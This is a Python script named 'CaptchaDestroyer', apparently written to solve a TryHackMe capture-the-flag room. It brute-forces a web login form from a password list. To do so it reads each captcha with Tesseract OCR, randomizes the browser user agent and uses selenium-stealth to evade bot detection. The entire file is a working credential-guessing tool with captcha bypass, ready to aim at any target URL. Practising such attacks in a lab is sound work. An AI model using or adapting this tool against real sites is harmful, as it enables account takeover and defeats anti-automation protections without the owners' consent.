from selenium.webdriver.common.by import By
from selenium.common.exceptions import NoSuchElementException, TimeoutException
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium_stealth import stealth
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC

import time
from fake_useragent import UserAgent
from PIL import Image
import pytesseract
import io


BANNER = r"""
 ________  ________  ________  _________  ________  ___  ___  ________                              
|\   ____\|\   __  \|\   __  \|\___   ___\\   ____\|\  \|\  \|\   __  \                             
\ \  \___|\ \  \|\  \ \  \|\  \|___ \  \_\ \  \___|\ \  \\\  \ \  \|\  \                            
 \ \  \    \ \   __  \ \   ____\   \ \  \ \ \  \    \ \   __  \ \   __  \                           
  \ \  \____\ \  \ \  \ \  \___|    \ \  \ \ \  \____\ \  \ \  \ \  \ \  \                          
   \ \_______\ \__\ \__\ \__\        \ \__\ \ \_______\ \__\ \__\ \__\ \__\                         
 ___\|_______|\|__|\|__|\|__|  _______\|__|__\|_______|\|__|\|__|\|__|\|__|_ _______   ________     
|\   ___ \|\  ___ \ |\   ____\|\___   ___\\   __  \|\   __  \    |\  \  /  /|\  ___ \ |\   __  \    
\ \  \_|\ \ \   __/|\ \  \___|\|___ \  \_\ \  \|\  \ \  \|\  \   \ \  \/  / | \   __/|\ \  \|\  \   
 \ \  \ \\ \ \  \_|/_\ \_____  \   \ \  \ \ \   _  _\ \  \\\  \   \ \    / / \ \  \_|/_\ \   _  _\  
  \ \  \_\\ \ \  \_|\ \|____|\  \   \ \  \ \ \  \\  \\ \  \\\  \   \/  /  /   \ \  \_|\ \ \  \\  \| 
   \ \_______\ \_______\____\_\  \   \ \__\ \ \__\\ _\\ \_______\__/  / /      \ \_______\ \__\\ _\ 
    \|_______|\|_______|\_________\   \|__|  \|__|\|__|\|_______|\___/ /        \|_______|\|__|\|__|
                       \|_________|                             \|___|/                             
"""


class CaptchaDestroyer:
    def __init__(self, target, passwords, username):
        self.target = target
        self.passwords = passwords
        self.username = username
        self.driver = None
        self.captcha_failures = 0
        self.password_failures = 0

        print(BANNER)
        print(
            "A fun, elevated solution I crafted for the captcha apocalypse THM room after my VM kept dying and need to re-write it."
        )
        print("Initializing driver...")
        self.driver = self._create_driver()
        print(
            f"Beginning brute force attack on {self.target} with passwords found in {self.passwords}."
        )
        self._run()

    def _create_driver(self):
        options = Options()
        ua = UserAgent()
        userAgent = ua.random
        options.add_argument("--no-sandbox")
        options.add_argument("--headless")
        options.add_argument("start-maximized")
        options.add_argument(f"user-agent={userAgent}")
        options.add_argument("--disable-dev-shm-usage")
        options.add_argument("--disable-cache")
        options.add_argument("--disable-gpu")

        driver = webdriver.Chrome(options=options)

        stealth(
            driver,
            languages=["en-US", "en"],
            vendor="Google Inc.",
            platform="Win32",
            webgl_vendor="Intel Inc.",
            renderer="Intel Iris OpenGL Engine",
            fix_hairline=True,
        )

        return driver

    def _get_captcha(self) -> str:
        try:
            WebDriverWait(self.driver, 10).until(
                EC.presence_of_element_located((By.TAG_NAME, "img"))
            )
        except TimeoutException:
            print("Captcha did not load in time")
            return None

        try:
            captcha_img_element = self.driver.find_element(By.TAG_NAME, "img")
        except NoSuchElementException:
            print(
                f"Unable to find image element. Please ensure you have run self.driver.get on your target."
            )
            return None

        captcha_png = captcha_img_element.screenshot_as_png
        image = Image.open(io.BytesIO(captcha_png))
        captcha_text = (
            pytesseract.image_to_string(
                image,
                config="--psm 7 -c tessedit_char_whitelist=ABCDEFGHIJKLMNOPQRSTUVWXYZ23456789",
            )
            .strip()
            .replace(" ", "")
            .replace("\n", "")
            .upper()
        )

        if not captcha_text or len(captcha_text) != 5:
            return None

        return captcha_text

    def _submit_form(self, password, captcha_text):
        user_el = self.driver.find_element(By.NAME, "username")
        pass_el = self.driver.find_element(By.NAME, "password")
        captcha_el = self.driver.find_element(By.NAME, "captcha_input")

        user_el.clear()
        pass_el.clear()
        captcha_el.clear()

        user_el.send_keys(self.username)
        pass_el.send_keys(password)
        captcha_el.send_keys(captcha_text)

        self.driver.find_element(By.ID, "login-bt").click()

    def _try_password(self, password):
        self.driver.get(self.target)

        captcha_text = self._get_captcha()
        if not captcha_text:
            print(f"Failed to extract captcha for {password}")
            self.captcha_failures += 1
            return None

        self._submit_form(password, captcha_text)

        time.sleep(2)

        try:
            self.driver.find_element(By.ID, "login-bt")
            if "Captcha failed" in self.driver.page_source:
                self.captcha_failures += 1
                print(f"Captcha failed for password: {password}")
            elif "Login failed" in self.driver.page_source:
                self.password_failures += 1
                print(f"Login failed for password: {password}")
        except NoSuchElementException:
            print(f"Password found for {self.username}! Password: {password}")
            return password

        return None

    def _run(self):
        with open(self.passwords) as passwords:
            for password in passwords:
                found_password = self._try_password(password.strip())
                if found_password:
                    break
                else:
                    continue

        self.driver.quit()
